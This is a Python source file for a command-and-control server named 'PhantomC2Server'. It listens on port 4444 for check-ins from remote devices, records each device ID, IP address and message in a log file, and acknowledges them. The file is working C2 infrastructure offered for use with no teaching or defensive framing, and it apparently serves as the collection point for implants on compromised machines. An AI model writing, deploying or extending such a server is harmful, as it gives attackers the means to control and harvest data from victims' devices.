import socket
import threading
import json
import sys
from datetime import datetime

class PhantomC2Server:
    def __init__(self, host="0.0.0.0", port=4444):
        self.host = host
        self.port = port
        self.running = False
        self.clients = {}
        self.lock = threading.Lock()

    def start(self):
        self.running = True
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.bind((self.host, self.port))
            sock.listen(10)
            sock.settimeout(1.0)

            print(f"[C2] Phantom C2 Server started on {self.host}:{self.port}")
            print(f"[C2] Waiting for connections...")

            while self.running:
                try:
                    client, addr = sock.accept()
                    thread = threading.Thread(target=self.handle_client, args=(client, addr))
                    thread.daemon = True
                    thread.start()
                except socket.timeout:
                    continue
                except Exception as e:
                    if self.running:
                        print(f"[C2] Accept error: {e}")

        except Exception as e:
            print(f"[C2] Server error: {e}")
        finally:
            sock.close()
            print("[C2] Server stopped")

    def stop(self):
        self.running = False

    def handle_client(self, client, addr):
        try:
            data = client.recv(8192).decode("utf-8", errors="replace")
            if data:
                timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                lines = data.strip().split("\n")
                info = {}
                for line in lines:
                    if ": " in line:
                        key, val = line.split(": ", 1)
                        info[key.strip()] = val.strip()

                device_id = info.get("DEVICE_ID", "UNKNOWN")
                message = info.get("MESSAGE", data)

                with self.lock:
                    self.clients[addr[0]] = {
                        "device_id": device_id,
                        "last_seen": timestamp,
                        "ip": addr[0]
                    }

                print(f"\n[{timestamp}] Device: {device_id} ({addr[0]})")
                print(f"  Message: {message[:200]}")
                print("-" * 60)

                with open("c2_log.txt", "a") as f:
                    f.write(f"[{timestamp}] {device_id} ({addr[0]}): {message}\n")

                ack = f"ACK {device_id}\n"
                client.send(ack.encode())
        except Exception as e:
            print(f"[C2] Client handler error: {e}")
        finally:
            client.close()

if __name__ == "__main__":
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 4444
    server = PhantomC2Server(port=port)
    try:
        server.start()
    except KeyboardInterrupt:
        print("\n[C2] Shutting down...")
        server.stop()
